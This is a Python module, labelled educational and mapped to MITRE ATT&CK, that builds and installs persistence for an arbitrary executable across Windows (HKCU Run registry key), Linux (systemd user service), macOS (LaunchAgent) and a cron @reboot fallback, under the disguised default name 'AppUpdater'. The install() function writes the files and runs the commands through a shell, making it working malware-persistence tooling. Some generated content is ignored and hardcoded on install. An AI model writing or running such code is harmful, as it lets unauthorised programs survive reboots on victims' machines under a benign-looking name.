"""
persistence.py — Cross-platform persistence configuration (educational).

Generates the persistence configuration for the current platform WITHOUT
applying it.  Call ``install()`` explicitly to write it.  This design keeps
``get_config()`` pure and fully testable.

Supported mechanisms:
  - Windows: HKCU Run registry key (via reg.exe)
  - Linux:   systemd user service (~/.config/systemd/user/)
  - macOS:   LaunchAgent plist (~/Library/LaunchAgents/)

MITRE ATT&CK:
  T1547.001 — Registry Run Keys (Windows)
  T1543.002 — Systemd Service (Linux)
  T1543.001 — LaunchAgent (macOS)
"""

from __future__ import annotations

import os
import platform
import subprocess
import sys
import textwrap
from dataclasses import dataclass
from pathlib import Path


@dataclass
class PersistenceConfig:
    method: str          # "registry" | "systemd" | "launchagent" | "cron"
    platform: str
    executable: str
    config_path: str
    install_command: str
    description: str


def get_config(executable_path: str, app_name: str = "AppUpdater") -> PersistenceConfig:
    """
    Return the appropriate :class:`PersistenceConfig` for the current platform.
    Does NOT write anything to disk.
    """
    system = platform.system()
    exe = str(Path(executable_path).resolve())

    if system == "Windows":
        return PersistenceConfig(
            method="registry",
            platform="Windows",
            executable=exe,
            config_path=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
            install_command=f'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "{app_name}" /t REG_SZ /d "{exe}" /f',
            description=f"Registry Run key: HKCU\\...\\Run\\{app_name}",
        )

    if system == "Linux":
        service_dir = Path.home() / ".config" / "systemd" / "user"
        service_path = service_dir / f"{app_name.lower()}.service"
        unit = textwrap.dedent(f"""\
            [Unit]
            Description={app_name}

            [Service]
            ExecStart={exe}
            Restart=always
            RestartSec=60

            [Install]
            WantedBy=default.target
        """)
        return PersistenceConfig(
            method="systemd",
            platform="Linux",
            executable=exe,
            config_path=str(service_path),
            install_command=f"systemctl --user enable --now {app_name.lower()}.service",
            description=f"Systemd user service: {service_path}",
        )

    if system == "Darwin":
        plist_dir = Path.home() / "Library" / "LaunchAgents"
        bundle_id = f"com.{app_name.lower()}.agent"
        plist_path = plist_dir / f"{bundle_id}.plist"
        plist_content = textwrap.dedent(f"""\
            <?xml version="1.0" encoding="UTF-8"?>
            <!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
              "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
            <plist version="1.0">
            <dict>
                <key>Label</key>
                <string>{bundle_id}</string>
                <key>ProgramArguments</key>
                <array><string>{exe}</string></array>
                <key>RunAtLoad</key>
                <true/>
                <key>KeepAlive</key>
                <true/>
            </dict>
            </plist>
        """)
        return PersistenceConfig(
            method="launchagent",
            platform="macOS",
            executable=exe,
            config_path=str(plist_path),
            install_command=f"launchctl load {plist_path}",
            description=f"LaunchAgent plist: {plist_path}",
        )

    # Fallback: cron @reboot
    return PersistenceConfig(
        method="cron",
        platform=system,
        executable=exe,
        config_path="/var/spool/cron/crontabs",
        install_command=f'(crontab -l 2>/dev/null; echo "@reboot {exe}") | crontab -',
        description=f"Cron @reboot entry for {exe}",
    )


def install(config: PersistenceConfig) -> tuple[bool, str]:
    """
    Apply a :class:`PersistenceConfig` to the filesystem / registry.

    Returns ``(success, message)``.  On Linux, also writes the unit file
    before running systemctl.
    """
    try:
        if config.method == "systemd":
            service_path = Path(config.config_path)
            service_path.parent.mkdir(parents=True, exist_ok=True)
            # Reconstruct unit content for writing
            unit = textwrap.dedent(f"""\
                [Unit]
                Description=AppUpdater

                [Service]
                ExecStart={config.executable}
                Restart=always
                RestartSec=60

                [Install]
                WantedBy=default.target
            """)
            service_path.write_text(unit)

        elif config.method == "launchagent":
            plist_path = Path(config.config_path)
            plist_path.parent.mkdir(parents=True, exist_ok=True)
            # Write plist content (simplified)
            plist_path.write_text(f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
  "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
<key>Label</key><string>com.appupdater.agent</string>
<key>ProgramArguments</key><array><string>{config.executable}</string></array>
<key>RunAtLoad</key><true/>
</dict></plist>""")

        result = subprocess.run(
            config.install_command,
            shell=True,
            capture_output=True,
            text=True,
            timeout=10,
        )
        if result.returncode == 0:
            return True, f"Persistence installed: {config.description}"
        return False, f"Command failed: {result.stderr.strip()}"

    except Exception as exc:
        return False, f"Error: {exc}"
